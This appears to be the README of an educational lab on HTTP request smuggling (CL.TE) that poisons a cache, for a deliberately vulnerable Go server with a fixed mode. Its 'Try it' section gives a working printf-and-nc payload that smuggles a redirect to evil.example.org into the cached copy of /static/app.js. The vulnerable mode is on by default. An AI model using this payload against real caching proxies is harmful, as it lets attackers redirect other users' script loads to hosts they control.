# Cache Poisoning via Request Smuggling

This challenge reproduces a caching front end and an origin that disagree on where a request ends. The front end reads the body by `Content-Length` and ignores `Transfer-Encoding`, the origin follows `Transfer-Encoding: chunked` (CL.TE). Both talk over one persistent connection, so the unread bytes of a smuggled request are glued to the next request, and the response to the smuggled request is cached under the URL of the request that follows it.

## How to run it

```bash
go run main.go serve
```

## Endpoints

- `GET /static/app.js` — a script
- `GET /go?to=<host>` — `302` to `https://<host>/`
- `GET /<anything else>` — `200 ok`

Responses carry `X-Cache: HIT|MISS` and are cached for 60 seconds (`GET` with a `200` or `302`, keyed by the request target).

## Modes

The server supports two modes, toggled with the `--vulnerable` flag on the `serve` command (defaults to `true`):

```bash
# vulnerable: CL.TE desync between the front end and the origin
go run main.go serve --vulnerable=true

# fixed: ambiguous requests (both headers, repeated Content-Length, Transfer-Encoding, whitespace before the colon) answer 400
go run main.go serve --vulnerable=false
```

## Try it

Send the smuggling request, then fetch the victim URL on a new connection:

```bash
BODY='0\r\n\r\nGET /go?to=evil.example.org HTTP/1.1\r\nX-Ignore: x'
printf "POST / HTTP/1.1\r\nHost: localhost\r\nContent-Length: $(printf "$BODY" | wc -c)\r\nTransfer-Encoding: chunked\r\n\r\n$BODY" | nc localhost 8080
curl -i "http://localhost:8080/static/app.js"   # served the smuggled redirect
```

The `Content-Length` covers the chunked terminator and the smuggled request prefix, which the origin does not consume. It is left waiting for its headers to end, and the next request on the shared connection completes it.

## Disclaimer

The challenges provided in this repository are designed to be educational and for testing purposes only. Do not attempt to exploit vulnerabilities in systems or APIs without proper authorization. Always ensure that you have the necessary permissions to conduct security testing on any system or application.

---

Learn more about API security at [Cerberauth](https://www.cerberauth.com/)
